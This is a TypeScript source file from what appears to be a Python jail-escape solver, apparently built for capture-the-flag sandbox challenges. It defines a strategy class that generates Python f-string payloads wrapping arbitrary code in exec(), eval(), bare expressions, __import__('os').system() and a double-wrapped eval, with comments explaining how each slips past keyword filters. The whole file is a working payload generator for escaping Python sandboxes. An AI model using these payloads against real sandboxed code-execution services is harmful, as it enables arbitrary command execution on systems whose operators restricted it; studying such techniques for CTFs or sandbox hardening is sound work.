import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';

/**
 * Format string strategy — uses Python f-strings to evaluate expressions
 * with side effects, bypassing jails that block exec()/eval() by keyword
 * but allow f-string syntax.
 *
 * How f-strings work for jail escape (Python 3.6+):
 *   f'{expr}' evaluates `expr` as a Python expression. Even though the
 *   result is converted to a string, ALL side effects of the expression
 *   still execute (function calls, __import__, etc.).
 *
 * Example: f'{__import__("os").system("ls")}' runs os.system("ls")
 * and returns the exit code as a string. The side effect (listing files)
 * happens regardless of what happens to the string value.
 *
 * Bypass value:
 * - Jails that block `exec(`, `eval(` by keyword but allow f'...'
 * - Jails that scan for known dangerous function names
 * - The `f''` prefix is not a function call and may not be in the filter list
 *
 * Payloads produced:
 * - f'{exec(code)}' — execute arbitrary code inside f-string expression
 * - f'{eval(code)}' — evaluate expression inside f-string
 * - f'{code}' — direct expression (when code is a single expression)
 */
export class FormatStringStrategy implements SolverStrategy {
  name = 'FormatString';
  description = 'Python f-string expression evaluation for jail escape bypass';

  solve(code: string, limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // Skip if builtins are blacklisted — all techniques rely on exec/eval/__import__
    if (limitations.keywordBlacklist?.includes('__builtins__')) {
      return results;
    }

    // Skip if fundamental syntax for f-strings is restricted
    if (limitations.noQuotes) return results;   // f'...' requires quotes
    if (limitations.noBrackets) return results; // {...} expression slots require braces

    // ── Technique 1: f-string with exec() wrapper ────────────────────
    // f'{exec("code")}' — works for ANY Python code (statements, expressions)
    // Uses double-quotes inside f-string for safety with single-quote code
    // JSON.stringify wraps in double-quotes and escapes inner quotes
    {
      const jsonCode = JSON.stringify(code);
      results.push(chainToResult({
        payload: `f'{exec(${jsonCode})}'`,
        technique: 'Format String: exec() inside f-string',
      }));
    }

    // ── Technique 2: f-string with eval() wrapper ───────────────────
    // f'{eval("code")}' — for expression-only contexts
    {
      const jsonCode = JSON.stringify(code);
      results.push(chainToResult({
        payload: `f'{eval(${jsonCode})}'`,
        technique: 'Format String: eval() inside f-string',
      }));
    }

    // ── Technique 3: Direct expression f-string ──────────────────────
    // f'{print(1)}' — only valid when code is a single expression
    // The expression is evaluated as-is (side effects happen)
    if (this.isExpression(code)) {
      const fStringPayload = this.buildBareFString(code);
      if (fStringPayload) {
        results.push(chainToResult({
          payload: fStringPayload,
          technique: 'Format String: bare expression in f-string',
        }));
      }
    }

    // ── Technique 4: __import__ inside f-string ──────────────────────
    // f'{__import__("os").system("cmd")}' — one-liner import + execute
    // Only when code looks like a shell command (no Python-specific syntax)
    if (!limitations.noDots && code.length > 0 && !code.includes('\n')) {
      const escapedCode = JSON.stringify(code);
      results.push(chainToResult({
        payload: `f'{__import__("os").system(${escapedCode})}'`,
        technique: 'Format String: __import__("os").system() in f-string',
      }));
    }

    // ── Technique 5: Double-wrapped eval ─────────────────────────────
    // eval(f'...') — eval of an f-string for jails that block f' prefix
    // but not eval() of constructed strings
    {
      const jsonCode = JSON.stringify(code);
      results.push(chainToResult({
        payload: `eval(f'{exec(${jsonCode})}')`,
        technique: 'Format String: eval(f{exec()}) double wrap',
      }));
    }

    return results;
  }

  /**
   * Check if user code is a single expression (not a statement),
   * meaning it can be used directly inside an f-string without exec().
   *
   * We use a conservative heuristic: reject known statement keywords
   * (import, for, while, if/elif/else, try/except, def, class, with, match)
   * and check for balanced delimiters.
   */
  private isExpression(code: string): boolean {
    const trimmed = code.trim();

    // Reject empty code
    if (trimmed.length === 0) return false;

    // Reject known statement keywords at the start
    const stmtKeywords = /\b(import|from|for|while|if|elif|else|try|except|finally|def|class|with|match|case|raise|yield|return|pass|break|continue|global|nonlocal|del|assert)\b/;
    if (stmtKeywords.test(trimmed)) return false;

    // Reject multi-statement (semicolons outside strings)
    if (this.containsSemicolonOutsideStrings(trimmed)) return false;

    // Reject assignment (= not == or != or <= or >= or += etc.)
    if (/(?<![=!<>])=(?!=)/.test(trimmed)) return false;

    return true;
  }

  /**
   * Check if a string contains semicolons outside of string literals.
   */
  private containsSemicolonOutsideStrings(s: string): boolean {
    let inSingle = false;
    let inDouble = false;
    for (let i = 0; i < s.length; i++) {
      const c = s[i];
      if (c === "'" && !inDouble) inSingle = !inSingle;
      else if (c === '"' && !inSingle) inDouble = !inDouble;
      else if (c === ';' && !inSingle && !inDouble) return true;
    }
    return false;
  }

  /**
   * Build a bare f-string payload with expression evaluated inside.
   * Returns null if the expression contains characters that would break
   * the f-string parser (quotes or closing braces).
   *
   * Python f-string expression slots cannot contain backslash escapes
   * before Python 3.12, so we must choose the delimiter (single/double
   * quote) that doesn't appear in the expression.
   */
  private buildBareFString(code: string): string | null {
    // Can't use bare f-string if code contains single quotes (breaks f'...' syntax)
    if (code.includes("'")) return null;
    // Can't use bare f-string if code contains double quotes
    if (code.includes('"')) return null;
    // } closes the expression slot prematurely
    if (code.includes('}')) return null;
    return `f'{${code}}'`;
  }
}
